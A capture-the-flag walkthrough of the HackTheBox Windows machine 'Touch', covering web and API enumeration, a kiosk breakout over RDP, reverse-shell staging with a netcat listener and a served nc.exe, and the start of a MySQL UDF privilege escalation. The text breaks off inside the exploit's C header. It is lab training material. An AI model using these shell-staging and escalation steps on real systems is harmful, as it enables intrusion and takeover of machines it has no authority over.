---
layout: writeup-layout.njk
title: "HTB Season 12: Touch — Full Walkthrough"
icon: "/img/touch/touch.webp"
date: 2026-11-30
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "windows", "api", "udf", "mysql"]
tldr: "A booking reference reused from the previous machine unlocks a kiosk device dashboard, leaking local credentials that lead to an RDP kiosk breakout, a stabilized reverse shell, and full SYSTEM access through a classic MySQL UDF privilege escalation."
description: "Full walkthrough of HTB's Touch (Easy, Windows): from a reused booking reference to API information disclosure, a kiosk-mode breakout over RDP, and privilege escalation to NT AUTHORITY\\SYSTEM via a MySQL UDF exploit."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Easy (585 xp) — Windows |
| **Machine Author** | TheCyberGeek |
| **Core Techniques** | Credential reuse, unauthenticated API information disclosure, kiosk-mode breakout, MySQL UDF privilege escalation |


### Attack Chain Overview

```mermaid
graph LR
A[Nmap Recon] --> B[Web & API Enumeration :8443]
B --> C["/api/status leaks device serial"]
C --> D[DeviceHub Dashboard: KioskUser creds leaked]
D --> E[RDP as KioskUser]
E --> F[Kiosk Breakout to cmd.exe]
F --> G[Netcat Reverse Shell]
G --> H[user.txt]
H --> I[ProgramData: plaintext MySQL root pw]
I --> J[Malicious UDF DLL via SMB]
J --> K["sys_exec() as NT AUTHORITY\SYSTEM"]
K --> L[root.txt]
```

### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Touch plays like an airport kiosk that trusts you a little too much. A name and booking code borrowed from a previous challenge get you into a web dashboard that happily hands back device login credentials in plain sight. From there, a kiosk screen that's supposed to keep you locked inside a scanner app lets you pop out into a full desktop with nothing more than a well-timed error pop-up. And once you're on the box, the database root password is just sitting in a batch script — the kind of oversight that turns a routine MySQL login into a one-way ticket to `NT AUTHORITY\SYSTEM`.

---

## 1. Challenge Description

**Machine Information**

In the Layover machine, you uncovered a name and a booking confirmation code. Maybe they'll come in handy here? `Jenny Crawford` / `KS7X2M`

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.5.137` (Touch, HTB) |
| Initial Information | `Jenny Crawford` / `KS7X2M` |
| Note | No challenge files were provided — just the credentials above, typical of a real-world pentest simulation |

## 2. Concepts You Need to Understand

- **API Information Disclosure:** When an endpoint returns more than it should to an unauthenticated (or under-authenticated) caller — in this case, a "just checking device status" route that quietly leaks a serial number used elsewhere as a login secret.
- **Kiosk Mode / Kiosk Breakout:** Kiosk mode locks an application into a single full-screen window so the end user can't reach the underlying desktop. It's only as strong as its error handling — an unhandled exception or a stray clickable URL in a pop-up is often enough to pop out into the OS.
- **Living-off-the-Land Binaries (LOLBins):** Using tools that already ship with Windows (here, `certutil`) to pull down attacker-controlled files instead of bringing in extra tooling that might get flagged.
- **MySQL UDF (User Defined Functions) Exploitation:** A technique that abuses MySQL's "bring your own function" feature to run operating-system commands. In short: MySQL lets you register a compiled library (`.so` on Linux, `.dll` on Windows) containing a custom function, and then runs that function with the privileges of the account the MySQL process runs as — often a highly privileged one. Pull it off, and "I have database access" becomes "I have OS-level code execution."

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I noticed first:** A small set of open ports, one of which (`8443`) turned out to be hosting a custom, branded web application instead of a generic IIS/HTTPAPI placeholder page.
**Initial hypothesis:** That custom app on `8443` is almost certainly the intended attack surface, and the leftover creds from Layover are meant to be used *somewhere* in this chain — just maybe not where I'd expect.
**Why that hypothesis made sense:** A Windows box with RPC/RDP/WinRM open but no obvious web app on the standard ports usually means the "real" entry point is hiding on a non-standard port — and `8443` delivering a login page for something called "Nexion DeviceHub" was exactly that signal.

#### Step 1 — RECONNAISSANCE
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the network layout on the target

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ sudo nmap -sCV <TARGET-IP>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-30 07:32 +0000
Nmap scan report for 10.129.5.137 (10.129.5.137)
Host is up (0.24s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Service
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8443/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-trane-info: Problem with XML parsing of /evox/about
|_http-server-header: Microsoft-HTTPAPI/2.0
| http-title: Nexion DeviceHub - Login
|_Requested resource was /login
|_http-cors: GET POST PUT OPTIONS
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 106.83 seconds
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Four ports stood out: `135/tcp` (MSRPC), `3389/tcp` (RDP), `5985/tcp` (WinRM), and `8443/tcp` (a custom HTTPAPI service). Here's how I read each one:

- **135/tcp — MSRPC (Microsoft Windows RPC):** The standard Windows RPC endpoint. Useful for enumeration (`rpcclient`, `enum4linux`) but rarely a direct entry point on its own — mainly confirms this is a Windows host and can occasionally leak user/share info.
- **3389/tcp — MS-WBT-Server (RDP):** Remote Desktop. High value once valid credentials are in hand from another foothold, as it opens up GUI/lateral access — but useless without creds, so just noted for later.
- **5985/tcp — WinRM (Microsoft HTTPAPI httpd 2.0):** WinRM over HTTP on its default port. High value if credentials (user + password/hash) turn up — `evil-winrm` is a one-liner away from a shell. A very common primary target on HTB Windows boxes. The `Not Found` title is expected; this isn't meant to be browsed like a website.
- **8443/tcp — Microsoft HTTPAPI httpd 2.0:** The most interesting one. The title reads `Nexion DeviceHub - Login` and redirects to `/login`. The `http-cors` header (`GET POST PUT OPTIONS`) hints at API/CORS handling, and the `http-trane-info` XML parsing error on `/evox/about` is a classic fingerprint of Trane/Nexion building-management (HVAC-style) device firmware. This looks like a custom web application — most likely the primary attack surface (login page, API, possible auth bypass or default creds).

#### Step 2 — Website Enumeration
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find hidden data that's useful for escalation

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

![Nexion DeviceHub login page on port 8443](/img/touch/step1.webp)
- Accessing the website interface on `:8443`, we land on a login page — but trying the initial access info we already have (`Jenny Crawford` / `KS7X2M`) here is a dead end, it simply doesn't apply.

> Inspect a source code
```bash
$ curl -si http://<TARGET-IP>:8443/login
```
- Digging through the page source for anything hidden.

> Do a directory enumeration using feroxbuster, to find hidden endpoints that might reveal more
```bash
$ feroxbuster -u http://<TARGET-IP>:8443 -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt 
```
- Looking for hidden directories that might matter for the next stage.

> Digging deeper into the /api endpoint
```bash
$ ffuf -u http://<TARGET-IP>:8443/api/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-mc 200,204,301,307,401,403 \
-fc 302
```
- Using ffuf for a faster, non-recursive pass.

```bash
$ curl -si http://<TARGET-IP>:8443/api/status
```
- Let's hit it and see what comes back!
- Accessing the Nexion DeviceHub dashboard using the serial number we just found.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
HTTP/1.1 200 OK
Transfer-Encoding: chunked
Content-Type: text/html; charset=utf-8
Server: Microsoft-HTTPAPI/2.0
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, PUT, OPTIONS
Access-Control-Allow-Headers: Content-Type
Date: Mon, 30 Nov 2026 15:09:41 GMT

<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>Nexion DeviceHub - Login</title><link rel="icon" href="/favicon.svg" type="image/svg+xml"><link rel="stylesheet" href="/css/style.css">
<style>body{display:flex;align-items:center;justify-content:center;min-height:100vh}.login-box{width:380px;background:#161a23;border:1px solid #2a2e38;border-radius:12px;padding:40px}.login-logo{width:48px;height:48px;background:#2563eb;border-radius:10px;display:flex;align-items:center;justify-content:center;font-weight:800;font-size:24px;color:#fff;margin:0 auto 20px}.login-title{text-align:center;font-size:18px;font-weight:700;color:#e0e0e0;margin-bottom:4px}.login-sub{text-align:center;font-size:12px;color:#666;margin-bottom:28px}.login-input{width:100%;padding:12px 14px;background:#0f1117;border:1px solid #2a2e38;border-radius:6px;color:#e0e0e0;font-size:14px;margin-bottom:16px}.login-input:focus{border-color:#2563eb;outline:none}.login-input::placeholder{color:#555}.login-btn{width:100%;padding:12px;background:#2563eb;color:#fff;border:none;border-radius:6px;font-size:14px;font-weight:600;cursor:pointer}.login-btn:hover{background:#1d4ed8}.login-error{background:#3b1c1c;border:1px solid #7f1d1d;color:#f87171;padding:10px 14px;border-radius:6px;font-size:12px;margin-bottom:16px;text-align:center}.login-hint{text-align:center;font-size:11px;color:#444;margin-top:20px;cursor:help}</style>
</head><body><div class="login-box"><div class="login-logo"><svg viewBox="0 0 36 36" width="28" height="28" fill="none" xmlns="http://www.w3.org/2000/svg"><rect x="2" y="4" width="32" height="28" rx="3" stroke="#fff" stroke-width="2.5"/><path d="M8 14h20M8 20h20M8 26h12" stroke="#60a5fa" stroke-width="2" stroke-linecap="round"/><rect x="10" y="1" width="16" height="6" rx="2" fill="#2563eb" stroke="#fff" stroke-width="1.5"/><circle cx="18" cy="4" r="1.5" fill="#fff"/></svg></div><div class="login-title">Nexion DocReader</div><div class="login-sub">DeviceHub DH-100 — Gate B7</div><form method="POST" action="/login"><input type="password" name="password" class="login-input" placeholder="Device password" autofocus required><button type="submit" class="login-btn">Sign In</button></form><div style="margin-top:16px;padding-top:16px;border-top:1px solid #2a2e38;text-align:center"><div style="font-size:10px;color:#555;letter-spacing:1px;margin-bottom:10px">STAFF ACCESS</div><button onclick="scanBadge()" id="badgeBtn" style="width:100%;padding:10px;background:#1a1e28;color:#888;border:1px solid #2a2e38;border-radius:6px;font-size:12px;cursor:pointer;font-family:monospace">Scan Staff Badge</button><div id="badgeStatus" style="font-size:11px;color:#555;margin-top:8px"></div></div><div class="login-hint" title="The default password is the device serial number included in your DeviceHub packaging.">Forgot your password?</div></div><script>function scanBadge(){var btn=document.getElementById('badgeBtn');var st=document.getElementById('badgeStatus');btn.disabled=true;btn.textContent='Scanning...';st.textContent='Place badge on scanner...';st.style.color='#0ea5e9';fetch('/login/badge',{method:'POST'}).then(r=>r.json()).then(d=>{if(d.success){st.textContent='Badge verified: '+d.name;st.style.color='#4ade80';setTimeout(()=>window.location.href=d.redirect,1000)}else{st.textContent=d.error||'Badge scan failed';st.style.color='#f87171';btn.disabled=false;btn.textContent='Scan Staff Badge'}}).catch(()=>{st.textContent='Scanner unavailable';st.style.color='#f87171';btn.disabled=false;btn.textContent='Scan Staff Badge'})}</script></body></html>
```

```html
<div class="login-hint" title="The default password is the device serial number included in your DeviceHub packaging.">Forgot your password?</div>
```
- This result hints that something else is hiding, waiting to be found — the login page itself tells us the default password *is* the device serial number.

```bash
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.129.5.137:8443/
 🚩  In-Scope Url          │ 10.129.5.137
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
302      GET        0l        0w        0c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        1l        2w       35c http://10.129.5.137:8443/api
200      GET        1l       37w      452c http://10.129.5.137:8443/favicon.ico
200      GET        1l       37w      452c http://10.129.5.137:8443/favicon.svg
200      GET        3l      124w     3572c http://10.129.5.137:8443/login
200      GET        1l       40w     3494c http://10.129.5.137:8443/css/style.css
200      GET        3l      124w     3572c http://10.129.5.137:8443/login/
[####################] - 41s     9514/9514    0s      found:6       errors:0      
[####################] - 27s     4751/4751    178/s   http://10.129.5.137:8443/ 
[####################] - 25s     4751/4751    191/s   http://10.129.5.137:8443/login/
```
- The most interesting find here is the `/api` endpoint — it clearly exists, but checking it returns a `403` with `{"error":"Authentication required"}`. So it's there but gated, which means it's worth enumerating further.

```bash

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.5.137:8443/api/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,307,401,403
 :: Filter           : Response status: 302
________________________________________________

status                  [Status: 200, Size: 116, Words: 3, Lines: 1, Duration: 234ms]
:: Progress: [4750/4750] :: Job [1/1] :: 170 req/sec :: Duration: [0:00:29] :: Errors: 0 ::
```
- Only one new endpoint turned up: `/api/status`. Looks promising — let's check it.

```bash
HTTP/1.1 200 OK
Transfer-Encoding: chunked
Content-Type: application/json
Server: Microsoft-HTTPAPI/2.0
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, PUT, OPTIONS
Access-Control-Allow-Headers: Content-Type
Date: Mon, 30 Nov 2026 15:46:45 GMT

{"device":"Nexion DeviceHub DH-100","serial":"<redacted>","firmware":"1.4.2","status":"online","uptime":56805}  
```
- We found the serial number mentioned earlier on the login page!

![Nexion DeviceHub dashboard — connected printer & scanner devices](/img/touch/step2.webp)
```text
Passport Scanner — Nexion DocReader SR-4200
Serial	NX-SR-2024-0042
Firmware	4.2.1
Connection	USB 3.0
Status	offline
Username	•••••••• show
Password	•••••••• show
```
```text
Boarding Pass Printer — Nexion TP-820
Serial	NX-TP-2024-0042
Firmware	2.8.3
Connection	USB 2.0
Status	offline
Username	•••••••• show
Password	•••••••• show
```

- Once inside, the dashboard shows two connected devices — a printer and a scanner — and right there it leaks a `KioskUser:<redacted>` credential.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The login page's weak default — the device serial number baked right into the page source — is the root of this chain. Directory enumeration surfaces the `/api` endpoint and its `/api/status` sub-path, which discloses that exact serial number. Using it to log in opens the device dashboard, which in turn leaks a fresh `KioskUser` credential for the next stage.

#### Step 3 — RDP Access as KioskUser
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find out what's possible once we're inside this RDP session

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ xfreerdp /v:<TARGET-IP> /u:KioskUser /p:'<redacted>' /sec:rdp /cert:ignore +clipboard /dynamic-resolution
```
- Connecting over RDP, since the initial network enumeration already confirmed the RDP port was open and reachable.

> Looking for a way to escape the kiosk view and reach a cmd shell
- Remember the two devices we saw powered on in the Nexion DeviceHub dashboard earlier? Try hitting Power Off on both.
- Follow the kiosk flow until the LOOKUP screen, then fill in BOOKING REF and LAST NAME with the initial info we have — `KS7X2M` / `CRAWFORD` — and click FIND BOOKING.
- With both devices powered off, clicking FIND BOOKING triggers an error pop-up. Click the URL that appears inside that pop-up, and we break out of the scanner kiosk view. To actually reach `cmd.exe` from there, use the `CTRL+O` shortcut.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
![RDP session landing on the Nexion kiosk scanner interface](/img/touch/step3.webp)
- Confirms the RDP session lands us straight on the kiosk scanner screen.

![Filling the lookup form with booking reference and last name](/img/touch/step4.webp)
![Triggering the error pop-up after powering off both devices](/img/touch/step5.webp)
![Error pop-up with the clickable URL that breaks out of the kiosk](/img/touch/step6.webp)
- Filling in the lookup form to trigger the error that lets us escape.

![Kiosk view broken out into the underlying desktop](/img/touch/step7.webp)
![cmd.exe reached via CTRL+O](/img/touch/step8.webp)
- Landed on `cmd.exe` at `C:\Windows\System32\cmd.exe`.
- Heads up: this cmd shell is painful to work with — copy-pasting commands is a nightmare — so I decided to pop a reverse shell instead.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

RDP access with the `KioskUser` credential drops us straight into the scanner kiosk app. Powering off both devices from the dashboard and then triggering a lookup with our known booking info forces an error pop-up — and that pop-up is the crack that lets us escape the locked-down kiosk view.

#### Step 4 — Getting a Stable Shell Using a Reverse Shell
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Get a shell comfortable enough to run commands and copy-paste freely

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
> Prep on the attacker box (Kali Linux)
```bash
$ ip -4 addr show tun0 | grep inet
$ export ATTACKER_IP=<ATTACKER-IP>
$ locate nc.exe | grep windows-resources
$ cp /usr/share/windows-resources/binaries/nc.exe .
$ sudo python3 -m http.server 80 
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```
- Staging the netcat binary to push over to the kiosk target.

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```
- Spinning up a listener to catch the callback.

> From the Windows RDP cmd.exe, grab the netcat binary with Windows' built-in certutil tool and fire it off to the listener on the attacker box

![Fetching nc.exe on the target via certutil](/img/touch/step9.webp)

![Launching nc.exe to call back to the attacker listener](/img/touch/step10.webp)

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
10.129.5.137 - - [30/Nov/2026 09:55:00] "GET /nc.exe HTTP/1.1" 200 -
10.129.5.137 - - [30/Nov/2026 09:55:01] "GET /nc.exe HTTP/1.1" 200 -
```
- Confirms `nc.exe` was fetched successfully.

```text
connect to [10.10.14.89] from (UNKNOWN) [10.129.5.137] 55465
Microsoft Windows [Version 10.0.26100.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Temp>whoami
whoami
kiosk-042\kioskuser

C:\Temp>whoami /all
whoami /all

USER INFORMATION
----------------

User Name           SID                                           
=================== ==============================================
kiosk-042\kioskuser S-1-5-21-2554513647-1216688035-3073314765-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID                                            Attributes                                        
====================================== ================ ============================================== ==================================================
Everyone                               Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
KIOSK-042\Printer Administrators       Alias            S-1-5-21-2554513647-1216688035-3073314765-1003 Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users           Alias            S-1-5-32-555                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4                                        Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113                                      Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                                                      


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled

ERROR: Unable to get user claims information.

C:\Temp>
```
- And there it is — the reverse shell landed!

```bash
C:\Temp>type C:\Users\KioskUser\Desktop\user.txt
type C:\Users\KioskUser\Desktop\user.txt
<redacted>
```
- Reading out the `user.txt` flag.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The clunky kiosk cmd shell gets fixed with a proper reverse shell: serve `nc.exe` with Python's `http.server`, pull it down on the Windows side with the built-in `certutil`, and fire it back at a listener on the attack box. The result is a stable reverse shell as `kiosk-042\kioskuser`, and with it, the `user.txt` flag at `C:\Users\KioskUser\Desktop\user.txt`.

#### Step 5 — Post-Exploitation: Local Enumeration
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Hunt for a privilege escalation path to Administrator or `NT AUTHORITY\SYSTEM`

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
C:\>dir
```
- Checking what's sitting in the root of `C:\`.

```bash
C:\>sc query type= service state= all | findstr /i "mysql"
```
- Remembering the MySQL service spotted earlier, I zero in on it.

```bash
C:\>dir "ProgramData"
```
- Heading straight into the directory that typically holds app data, configs, logs, and automation scripts.

```bash
C:\>dir "ProgramData\HTB Airways"
```
- Digging deeper.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
 Directory of C:\

09/15/2026  02:27 PM    <DIR>          inetpub
04/04/2026  01:34 PM    <DIR>          MySQL
03/31/2024  11:26 PM    <DIR>          PerfLogs
09/30/2026  11:23 AM    <DIR>          Program Files
04/01/2024  12:31 AM    <DIR>          Program Files (x86)
11/30/2026  08:55 AM    <DIR>          Temp
04/04/2026  05:56 AM    <DIR>          Users
09/24/2026  10:18 AM    <DIR>          Windows
               0 File(s)              0 bytes
               8 Dir(s)   8,647,286,784 bytes free
```
- The root directory lists 8 folders.

```text
sc query type= service state= all | findstr /i "mysql"
SERVICE_NAME: MySQL80
DISPLAY_NAME: MySQL 8.0
```
- Curious, so I check the service's version details.

```text
Directory of C:\ProgramData

04/04/2026  10:15 PM    <DIR>          HTB Airways
04/04/2026  05:47 AM               122 htb-backend.bat
04/04/2026  05:47 AM               140 htb-frontend.bat
09/24/2026  12:14 PM             1,336 KioskStartup.bat
04/04/2026  10:55 PM    <DIR>          Nexion
04/04/2026  09:39 AM               121 NexionPrinter.bat
04/04/2026  06:31 AM    <DIR>          Package Cache
09/15/2026  02:44 PM    <DIR>          Packages
04/04/2026  09:51 AM                24 pwned.txt
07/16/2025  10:36 PM    <DIR>          regid.1991-06.com.microsoft
03/31/2024  11:26 PM    <DIR>          SoftwareDistribution
04/01/2024  12:03 AM    <DIR>          ssh
09/24/2026  09:52 AM    <DIR>          USOPrivate
03/31/2024  11:26 PM    <DIR>          USOShared
07/16/2025  10:40 PM    <DIR>          VMware
               5 File(s)          1,743 bytes
              10 Dir(s)   8,639,889,408 bytes free
```
- There's an `HTB Airways` directory, fitting the season's theme. Could be a custom app — let's peek inside, it might be hiding config data worth having.

```text
Directory of C:\ProgramData\HTB Airways

04/04/2026  10:15 PM    <DIR>          .
04/04/2026  01:57 PM               286 db-config.ini
04/04/2026  01:52 PM            10,724 db-sync-replica.ps1
04/04/2026  06:34 PM               117 refresh-dates.bat
04/04/2026  10:58 PM             2,282 refresh-dates.sql
               4 File(s)         13,409 bytes
               1 Dir(s)   8,641,245,184 bytes free
```
- These results look interesting — let's go through them one by one.

> Examining them top to bottom, and this is where I hit something interesting.
```text
C:\>type "ProgramData\HTB Airways\^Hdb-config.ini
type "ProgramData\HTB Airwaysdb-config.ini
The filename, directory name, or volume label syntax is incorrect.

C:\>type "ProgramData\HTB Airways\db-config.ini"
type "ProgramData\HTB Airways\db-config.ini"
Access is denied.

C:\>type "ProgramData\HTB Airways\db-sync-replica.ps1"
type "ProgramData\HTB Airways\db-sync-replica.ps1"
Access is denied.

C:\>type "ProgramData\HTB Airways\refresh-dates.bat"
type "ProgramData\HTB Airways\refresh-dates.bat"
@echo off
C:\MySQL\bin\mysql.exe -u root -p<redacted> < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```
- We can see leftover command history from a root-level MySQL login, with the password stored right there in plaintext on the CLI. That gives us the root password for the `mysql.exe` service — the question now is what we can actually do with it for privesc.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Local enumeration confirms that directories like `\ProgramData` are worth checking — they often hold leftover configuration data. In Touch's case, that pays off directly: a batch script still carries a plaintext root password left over from a previous MySQL login.

## 4. Exploitation / Solution

#### Step 6 — Privilege Escalation via MySQL UDF (User Defined Function) Exploitation
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Turn the root MySQL creds into full system access

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
> Searching around for "what privesc techniques exist when you have root MySQL credentials on Windows?"
- The top answer, every time: User Defined Functions (UDF) exploitation.
- UDF exploitation abuses MySQL's "bring your own function" feature to run OS commands. In short: MySQL lets you register a library file (`.so` on Linux, `.dll` on Windows) containing a custom function, and then runs that function with the privileges of whatever account the MySQL process runs as — often `root`. Pull it off, and "I have database access" becomes "I have OS-level code execution."
- Why this counts as privilege escalation: UDF execution happens inside the `mysqld` process. If the MySQL service runs as `LocalSystem` (Windows) or `root` (Linux), any command run through the UDF inherits that token/privilege — not the privilege of the authenticated database user. It's token inheritance, not a memory-corruption bug.

> The prerequisites that need to line up:
- **Database access:** A MySQL credential with high privileges (ideally `root`) — already have it.
- **Write permission:** The MySQL user needs `FILE` and `INSERT` privileges to write a file into the plugin directory.
- **Plugin location:** Find out where MySQL's `plugin_dir` actually is (e.g. `/usr/lib/mysql/plugin/`) — that's the "home" our UDF DLL needs to land in.

> Validating the prerequisites
```bash
C:\>echo [GATE 1] Service Context & sc qc MySQL80 & echo. & echo [GATE 2] MySQL Architecture & C:\MySQL\bin\mysql.exe -u root -p<redacted> -e "SELECT @@version, @@version_compile_machine, @@plugin_dir;" & echo. & echo [GATE 3] ACL Plugin Dir & icacls "C:\MySQL\lib\plugin"
```
- This checks every prerequisite the UDF exploit needs.

> Weaponization
```h
$ nano mysql_udf.h
#ifndef MYSQL_UDF_H
#define MYSQL_UDF_H

#include <stdbool.h>

// Official MySQL data type enum
enum Item_result {
  INVALID_RESULT = -1, STRING_RESULT = 0, REAL_RESULT,
  INT_RESULT, ROW_RESULT, DECIMAL_RESULT
};

// Argument structure MySQL sends to our function
typedef struct {
  unsigned int arg_count;
  enum Item_result *arg_type;
  char **args;
  unsigned long *lengths;
  char *maybe_null;
  char **attributes;
  unsigned long *attribute_lengths;
  void *extension;
} UDF_ARGS;

// Function initialization structure
typedef struct {
  bool maybe_null;
  unsigned int decimals;
  unsigned long max_length;
  char *ptr;
